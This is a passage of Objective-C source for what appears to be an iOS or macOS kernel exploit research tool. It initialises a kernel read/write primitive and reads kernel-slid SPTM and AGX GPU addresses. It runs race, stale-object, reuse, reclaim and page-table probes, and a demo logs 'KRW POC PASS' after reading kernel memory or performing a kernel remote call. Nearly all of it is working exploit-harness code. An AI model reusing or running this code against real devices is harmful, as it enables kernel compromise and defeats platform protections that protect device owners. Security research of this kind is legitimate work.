        add([@"counters@after-agx-reads " stringByAppendingString:ProbeCountersSummary()]);
      }
      if (doSPTM) {
        add(ProbeRead(@"sptm-H-ptr(no-slide)", kProbeSPTMHPointer, 0, 8));
        add(ProbeRead(@"sptm-remove_ctx_id(no-slide)", kProbeSPTMRemoveCtxID, 0, 16));
        add([@"counters@after-sptm-reads " stringByAppendingString:ProbeCountersSummary()]);
      }

      if (doMetal) @autoreleasepool {
        id<MTLDevice> device = MTLCreateSystemDefaultDevice();
        if (!device) {
            add(@"metal: no default device");
        } else {
            add([NSString stringWithFormat:@"metal device=%@", device.name]);
            for (int round = 1; round <= 3; ++round) {
                NSString* tag = [NSString stringWithFormat:@"r%d", round];
                ProbeMetalWorkload(tag, device, add);
                add([NSString stringWithFormat:@"%@ after-workload %@", tag, ProbeCountersSummary()]);
                add(ProbeRead([NSString stringWithFormat:@"%@ %@", tag, kProbeFlagAddress], kProbeAGXFlag, info.kernelSlide, 8));
                usleep(200000);
                add([NSString stringWithFormat:@"%@ after-release %@", tag, ProbeCountersSummary()]);
            }
            add(@"sleep 3s (gpu idle)");
            sleep(3);
            add([@"counters@idle " stringByAppendingString:ProbeCountersSummary()]);
            add(ProbeRead(@"idle agx-uat-flag", kProbeAGXFlag, info.kernelSlide, 8));
            ProbeMetalWorkload(@"wake", device, add);
            add([@"counters@wake " stringByAppendingString:ProbeCountersSummary()]);
            sleep(1);
            add([@"counters@after-wake-idle " stringByAppendingString:ProbeCountersSummary()]);
            add(ProbeRead(@"after-wake agx-uat-flag", kProbeAGXFlag, info.kernelSlide, 8));
        }
      }

      if (doChurn) {
        ProbeRunChurn(info.kernelSlide, doStorm, add);
      }
      if (doDeath) {
        ProbeRunDeath(info.kernelSlide, add);
      }
      if (doReset) {
        ProbeRunReset(info.kernelSlide, add);
      }
      if (doIdle) {
        ProbeRunIdle(info.kernelSlide, add);
      }
      if (doWriteH) {
        ProbeRunWriteH(info.kernelSlide, add);
      }
      if (doSlots) {
        ProbeRunSlots(info.kernelSlide, add);
      }
      if (doWatch) {
        ProbeRunWatch(info.kernelSlide, add);
      }
      if (doSleepWatch) {
        ProbeRunSleepWatch(info.kernelSlide, add);
      }
      if (doStale) {
        ProbeRunStale(info.kernelSlide, add);
      }
      if (doRace) {
        ProbeRunRace(info.kernelSlide, add);
      }
      if (doReuse) {
        ProbeRunReuse(info.kernelSlide, add);
      }
      if (doReclaim) {
        ProbeRunReclaim(info.kernelSlide, add);
      }
      if (doPte) {
        ProbeRunPte(info.kernelSlide, add);
      }
      if (doNocopy) {
        ProbeRunNocopy(info.kernelSlide, add);
      }
      if (doNocopy2) {
        ProbeRunNocopy2(info.kernelSlide, add);
      }

      add([@"counters@pre-deinit " stringByAppendingString:ProbeCountersSummary()]);
      int deinitStatus = krw_deinit();
      if (deinitStatus != KRWStatusOK) add([NSString stringWithFormat:@"krw_deinit failed: %@", krw_last_error()]);
      add([@"counters@end " stringByAppendingString:ProbeCountersSummary()]);
      add(@"=== Terminus Probe done ===");

      NSString* report = [lines componentsJoinedByString:@"\n"];
      NSString* path = ProbeReportPath();
      if (path) {
        NSError* writeError = nil;
        if (![report writeToFile:path atomically:YES encoding:NSUTF8StringEncoding error:&writeError]) {
          os_log_with_type(OS_LOG_DEFAULT, OS_LOG_TYPE_DEFAULT, "[Probe] report write failed: %{public}@", writeError);
        }
      }
      finish(deinitStatus == KRWStatusOK, report);
    });
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}
